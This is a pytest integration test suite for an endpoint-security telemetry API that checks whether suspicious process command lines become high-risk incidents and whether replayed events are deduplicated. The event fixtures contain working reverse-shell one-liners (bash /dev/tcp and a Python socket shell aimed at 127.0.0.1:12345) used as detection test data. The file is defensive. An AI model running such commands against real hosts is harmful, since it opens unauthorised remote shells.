"""Real PostgreSQL/HTTP ingestion; command payloads here are synthetic test evidence."""

import os
from datetime import UTC, datetime, timedelta
from uuid import UUID, uuid4

import httpx
import pytest
from sqlalchemy import delete, func, select
from sqlalchemy.orm import selectinload

from aegisx_api.config import Settings
from aegisx_api.main import create_app
from aegisx_api.models.correlation import CorrelationCandidate
from aegisx_api.models.detection import Detection
from aegisx_api.models.device import Device
from aegisx_api.models.event import Event
from aegisx_api.models.incident import Incident


def command_event(pid: int, argv: list[str], executable: str, *, complete: bool = True) -> dict:
    now = datetime.now(UTC)
    return {
        "id": str(uuid4()),
        "schema_version": 1,
        "timestamp": now.isoformat(),
        "event_type": "process.command_line_observed",
        "source": "process_snapshot",
        "severity_hint": "normal",
        "metadata": {},
        "data": {
            "pid": pid,
            "ppid": 1,
            "name": executable.rsplit("/", 1)[-1],
            "executable": executable,
            "user": "test-student",
            "command_line": argv,
            "command_line_complete": complete,
            "started_at": (now - timedelta(seconds=1)).isoformat(),
        },
    }


@pytest.mark.integration
@pytest.mark.asyncio
async def test_behavior_http_ingestion_creates_high_incidents_and_replay_is_idempotent() -> None:
    url = os.getenv("AEGISX_TEST_POSTGRES_URL")
    if url is None:
        pytest.skip("requires dedicated PostgreSQL")
    app = create_app(Settings(_env_file=None, environment="test", database_url=url))
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://test"
        ) as client:
            registration = await client.post(
                "/api/v1/devices/register",
                json={
                    "external_id": f"behavior-test-{uuid4()}",
                    "name": "Behavior integration",
                    "os": "Linux",
                    "os_version": "test",
                    "kernel": "test",
                    "architecture": "x86_64",
                },
            )
            assert registration.status_code == 201
            token = registration.json()["token"]
            device_id = UUID(registration.json()["device"]["id"])
            headers = {"Authorization": f"Bearer {token}"}
            events = [
                command_event(
                    42001,
                    [
                        "/bin/bash",
                        "-c",
                        "HISTFILE=/dev/null; bash -i > /dev/tcp/127.0.0.1/12345 0<&1 2>&1; wait",
                    ],
                    "/bin/bash",
                ),
                command_event(
                    42002,
                    [
                        "/usr/bin/python3",
                        "-c",
                        "import socket,subprocess; "
                        "s=socket.socket(); s.connect(('127.0.0.1',12345)); "
                        "subprocess.call(['/bin/sh'],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())",
                    ],
                    "/usr/bin/python3",
                ),
                command_event(
                    42003, ["/bin/bash", "-c", "HISTFILE=/dev/null; sleep 1"], "/bin/bash"
                ),
                command_event(
                    42004,
                    ["/bin/bash", "-c", "bash -i > /dev/tcp/127.0.0.1/12345 0<&1 2>&1; wait"],
                    "/bin/bash",
                    complete=False,
                ),
            ]
            try:
                response = await client.post(
                    "/api/v1/telemetry/events", headers=headers, json={"events": events}
                )
                assert response.status_code == 202, response.text
                assert response.json() == {"accepted": 4, "duplicates": 0}
                async with app.state.session_factory() as session:
                    incidents = list(
                        (
                            await session.scalars(
                                select(Incident)
                                .where(Incident.device_id == device_id)
                                .options(
                                    selectinload(Incident.events),
                                    selectinload(Incident.detections),
                                    selectinload(Incident.candidates),
                                )
                            )
                        ).all()
                    )
                    assert sorted(i.risk_score for i in incidents) == [95, 100]
                    assert all(
                        i.status == "OPEN" and i.disposition == "UNDETERMINED" for i in incidents
                    )
                    assert all(i.confidence == "high" and len(i.events) == 1 for i in incidents)
                    assert all(i.policy_id == "STRONG_COMMAND_POLICY" for i in incidents)
                    assert all(i.candidates and i.detections for i in incidents)
                    assert (
                        await session.scalar(
                            select(func.count())
                            .select_from(Event)
                            .where(Event.device_id == device_id)
                        )
                        == 4
                    )
                    assert (
                        await session.scalar(
                            select(func.count())
                            .select_from(CorrelationCandidate)
                            .where(CorrelationCandidate.device_id == device_id)
                        )
                        == 2
                    )
                    before = {i.id: (i.risk_score, i.version) for i in incidents}
                replay = await client.post(
                    "/api/v1/telemetry/events", headers=headers, json={"events": events}
                )
                assert replay.json() == {"accepted": 0, "duplicates": 4}
                async with app.state.session_factory() as session:
                    after = {
                        i.id: (i.risk_score, i.version)
                        for i in (
                            await session.scalars(
                                select(Incident).where(Incident.device_id == device_id)
                            )
                        ).all()
                    }
                    assert after == before
            finally:
                async with app.state.session_factory.begin() as session:
                    await session.execute(delete(Device).where(Device.id == device_id))


@pytest.mark.integration
@pytest.mark.asyncio
async def test_incident_failure_preserves_authoritative_command_event_and_detection(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    url = os.getenv("AEGISX_TEST_POSTGRES_URL")
    if url is None:
        pytest.skip("requires dedicated PostgreSQL")
    app = create_app(Settings(_env_file=None, environment="test", database_url=url))

    async def fail_promotion(*args: object, **kwargs: object) -> None:
        raise RuntimeError("forced integration failure")

    monkeypatch.setattr(app.state.incident_service, "process_candidate", fail_promotion)
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://test"
        ) as client:
            registration = await client.post(
                "/api/v1/devices/register",
                json={
                    "external_id": f"behavior-failure-{uuid4()}",
                    "name": "Behavior failure integration",
                    "os": "Linux",
                    "os_version": "test",
                    "kernel": "test",
                    "architecture": "x86_64",
                },
            )
            device_id = UUID(registration.json()["device"]["id"])
            headers = {"Authorization": f"Bearer {registration.json()['token']}"}
            event = command_event(
                43001,
                ["/bin/bash", "-c", "bash -i > /dev/tcp/127.0.0.1/12345 0<&1 2>&1; wait"],
                "/bin/bash",
            )
            try:
                response = await client.post(
                    "/api/v1/telemetry/events", headers=headers, json={"events": [event]}
                )
                assert response.status_code == 202, response.text
                async with app.state.session_factory() as session:
                    assert await session.get(Event, UUID(event["id"])) is not None
                    assert (
                        await session.scalar(
                            select(func.count())
                            .select_from(Detection)
                            .where(Detection.device_id == device_id)
                        )
                        == 1
                    )
                    assert (
                        await session.scalar(
                            select(func.count())
                            .select_from(CorrelationCandidate)
                            .where(CorrelationCandidate.device_id == device_id)
                        )
                        == 1
                    )
                    assert (
                        await session.scalar(
                            select(func.count())
                            .select_from(Incident)
                            .where(Incident.device_id == device_id)
                        )
                        == 0
                    )
            finally:
                async with app.state.session_factory.begin() as session:
                    await session.execute(delete(Device).where(Device.id == device_id))
